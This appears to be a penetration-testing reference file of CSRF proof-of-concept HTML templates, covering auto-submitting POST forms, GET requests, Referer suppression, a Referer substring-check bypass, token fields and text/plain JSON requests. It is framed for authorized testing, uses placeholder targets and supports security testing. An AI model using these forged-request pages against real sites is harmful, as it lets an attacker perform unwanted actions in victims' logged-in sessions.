# 03 — CSRF PoC Templates

## 1. How to use this file

These are starting templates for **authorized testing with controlled accounts**. Replace every placeholder with values from the captured legitimate request. Do not assume a template works simply because it loads: test it in a real browser and verify the resulting state change.

### Before adapting a template

Record:

- Exact target origin and endpoint.
- Required HTTP method.
- Required parameter names and values.
- Request Content-Type and whether the browser can send it.
- CSRF token behavior.
- Session cookie and SameSite behavior.
- Origin and Referer validation.
- Any confirmation or multi-step workflow.

Use a clearly distinguishable, reversible test value that you control.

## 2. Baseline POST form

Use when the target accepts a cross-origin form POST and the required security controls are absent or bypassed.

```html
<!doctype html>
<html lang="en">
<head>
    <meta charset="utf-8">
    <title>Controlled CSRF Test</title>
</head>
<body>
    <form id="csrf-form"
          action="https://TARGET_HOST/TARGET_PATH"
          method="POST">
        <input type="hidden" name="PARAMETER_1" value="CONTROLLED_TEST_VALUE">
        <input type="hidden" name="PARAMETER_2" value="SECOND_REQUIRED_VALUE">
    </form>

    <script>
        document.getElementById('csrf-form').submit();
    </script>
</body>
</html>
```

Notes:

- Set `action` to the exact endpoint.
- Match the captured method.
- Add one hidden input for each required form parameter.
- HTML forms can submit URL-encoded or multipart form data (and `text/plain` in applicable configurations); they do not natively generate an `application/json` request body.
- The browser attaches applicable cookies automatically, subject to cookie and browser policies.

## 3. GET-based request: background resource

Use only when the application actually performs the state change through a GET request and the relevant authentication cookie is eligible in a subresource context.

```html
<!doctype html>
<html lang="en">
<head>
    <meta charset="utf-8">
    <title>Controlled GET CSRF Test</title>
</head>
<body>
    <img
        src="https://TARGET_HOST/TARGET_PATH?PARAMETER=CONTROLLED_TEST_VALUE"
        alt=""
        hidden>
</body>
</html>
```

This causes a background GET request. It is not a top-level navigation. A `SameSite=Lax` cookie is generally not sent on a cross-site image/subresource request.

## 4. GET-based request: top-level navigation

Use only when a state-changing GET action is confirmed and a visible navigation is acceptable for the controlled test.

```html
<!doctype html>
<html lang="en">
<head>
    <meta charset="utf-8">
    <title>Controlled GET Navigation Test</title>
</head>
<body>
    <script>
        window.location.href =
            'https://TARGET_HOST/TARGET_PATH?PARAMETER=CONTROLLED_TEST_VALUE';
    </script>
</body>
</html>
```

A top-level cross-site safe navigation is generally eligible for a `SameSite=Lax` cookie, subject to browser policy and the cookie's other attributes. The browser leaves the exploit page and navigates to the target.

## 5. Referer suppression test

Use when investigating a server-side fallback that may accept a request if the Referer header is absent.

```html
<!doctype html>
<html lang="en">
<head>
    <meta charset="utf-8">
    <meta name="referrer" content="no-referrer">
    <title>Controlled Referer Test</title>
</head>
<body>
    <form id="csrf-form"
          action="https://TARGET_HOST/TARGET_PATH"
          method="POST">
        <input type="hidden" name="PARAMETER" value="CONTROLLED_TEST_VALUE">
    </form>

    <script>
        document.getElementById('csrf-form').submit();
    </script>
</body>
</html>
```

Expected behavior to inspect:

- The browser should omit the Referer header for the outgoing request under this policy.
- The Origin header may still be present. `no-referrer` does not suppress Origin.
- The server must actually accept the request and the state change must be verified.

Alternative: configure the HTTP response header `Referrer-Policy: no-referrer` on the PoC host instead of using the meta element. Do not set conflicting policies in both places.

## 6. Broken Referer substring-validation test

Use only after evidence suggests that the server checks whether the trusted hostname appears anywhere inside the Referer string instead of parsing and validating the actual origin.

```html
<!doctype html>
<html lang="en">
<head>
    <meta charset="utf-8">
    <meta name="referrer" content="unsafe-url">
    <title>Controlled Referer Validation Test</title>
</head>
<body>
    <form id="csrf-form"
          action="https://TARGET_HOST/TARGET_PATH"
          method="POST">
        <input type="hidden" name="PARAMETER" value="CONTROLLED_TEST_VALUE">
    </form>

    <script>
        // Keep the page on the PoC origin, but put the target hostname in its URL.
        history.pushState(
            {},
            '',
            '/?TARGET_HOST'
        );

        document.getElementById('csrf-form').submit();
    </script>
</body>
</html>
```

Why the pieces matter:

- `history.pushState()` changes the current path/query without changing the page's origin or reloading the document.
- `unsafe-url` asks the browser to send the full source URL, including its path and query, in the Referer header for the cross-origin request.
- A weak backend substring check may find `TARGET_HOST` inside the attacker's URL and mistakenly accept it.

This only demonstrates a vulnerability if the target's server-side validation is actually weak and the browser sends the expected Referer. A strict Origin check or correct parsed-origin validation should reject the attack. Verify the actual request in DevTools or Burp.

**Privacy warning:** `unsafe-url` can disclose the full source path and query to the target. Use it only in a controlled PoC; it is generally unsuitable as a production-wide policy.

Alternative configuration: instead of the HTML meta element, the PoC server can return the HTTP response header:

```http
Referrer-Policy: unsafe-url
```

## 7. Token parameter template — only for a demonstrated token weakness

A token field can be added to a form only when you have demonstrated that the value you can supply is accepted under the target session and attack conditions. A random or stale token will not become valid just by adding the parameter.

```html
<form id="csrf-form"
      action="https://TARGET_HOST/TARGET_PATH"
      method="POST">
    <input type="hidden" name="csrf" value="VALID_TESTED_TOKEN_VALUE">
    <input type="hidden" name="PARAMETER" value="CONTROLLED_TEST_VALUE">
</form>
<script>
    document.getElementById('csrf-form').submit();
</script>
```

Before using this pattern, record:

- Where the token came from.
- Whether it is tied to the current session.
- Whether it is single-use or time-limited.
- Whether it is bound to an endpoint or action.
- Whether it can realistically be obtained or supplied in the attacker scenario.

If a token is single-use, refresh it before final verification. Do not claim token bypass solely because a token from your own account works in the same session.

## 8. JSON-style endpoint: conditional investigation pattern

A classic HTML form cannot set `Content-Type: application/json`. A `fetch()` request with `mode: 'no-cors'` is limited to CORS-safelisted request properties and content types. In some applications, a server may parse a JSON-formatted body even when the Content-Type is `text/plain`; in that specific configuration, the following pattern may be testable:

```html
<!doctype html>
<html lang="en">
<head>
    <meta charset="utf-8">
    <title>Controlled JSON-Body CSRF Test</title>
</head>
<body>
    <script>
        fetch('https://TARGET_HOST/API_PATH', {
            method: 'POST',
            mode: 'no-cors',
            credentials: 'include',
            headers: {
                'Content-Type': 'text/plain'
            },
            body: JSON.stringify({
                PARAMETER: 'CONTROLLED_TEST_VALUE'
            })
        });
    </script>
</body>
</html>
```

Important limitations:

- `credentials: 'include'` requests credential inclusion for the cross-origin fetch, but it does not override SameSite rules, third-party-cookie blocking, or other browser restrictions.
- `no-cors` does not let the script read the response; the response is opaque.
- `text/plain` is not `application/json`. This pattern works only if the server accepts and parses the body in this form and the request can be sent without a preflight.
- If the server strictly requires `application/json`, this pattern does not bypass that requirement. Do not report a CSRF finding without a working, browser-valid path.

## 9. Multi-step actions

Do not assume a one-form PoC is sufficient when the application requires an initiation request followed by confirmation, token retrieval, or another step.

For a multi-step flow:

1. Capture and understand every legitimate request in order.
2. Determine whether each step requires a fresh token, user interaction, or a server-generated value.
3. Test each step independently with controlled data.
4. Determine whether redirects can complete the flow or whether the user must interact with a confirmation page.
5. Build an automated sequence only if the browser can legitimately perform the required sequence from the attacker-controlled page.
6. Document timing dependencies and any required user interaction honestly.

A first request that succeeds does not prove the full sensitive action can be completed automatically.

## 10. Template adaptation checklist

- [ ] Replaced `TARGET_HOST` and `TARGET_PATH` with the exact in-scope target.
- [ ] Matched the actual HTTP method.
- [ ] Included all required parameter names and values.
- [ ] Used a controlled, reversible test value.
- [ ] Confirmed the request type and Content-Type are browser-compatible.
- [ ] Considered CSRF token requirements and token freshness.
- [ ] Considered SameSite and browser privacy restrictions.
- [ ] Inspected the generated request in the browser.
- [ ] Verified the actual server-side state change.
- [ ] Restored the test account and removed hosted PoC content when appropriate.
